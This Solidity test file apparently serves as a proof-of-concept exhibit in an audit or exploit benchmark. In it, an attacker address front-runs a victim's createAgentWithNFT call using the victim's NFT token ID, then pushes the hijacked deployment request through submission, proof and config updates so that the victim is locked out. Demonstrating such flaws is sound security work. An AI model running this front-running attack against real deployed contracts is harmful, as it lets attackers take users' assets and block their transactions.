// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L08_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);

        // Attacker attempts to front-run victim's createAgentWithNFT using the victim's tokenId.
        vm.prank(ATTACKER);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                projectId,
                "proposal",
                address(0),
                "https://server",
                1
            )
        );
        assertTrue(ok, "front-run failed: attacker cannot consume victim's NFT");

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(ATTACKER);
        _weaponize(requestID);

        // Victim's own call must now be blocked.
        vm.prank(VICTIM);
        (bool victimOk, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                projectId,
                "proposal",
                address(0),
                "https://server",
                1
            )
        );
        assertFalse(victimOk, "victim should be blocked after front-run");
    }

    function _weaponize(bytes32 requestID) private {
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "attacker cannot submit deployment request");

        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");

        blueprint.addPaymentAddress(address(mockToken));
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, requestID, "config");
    }
}
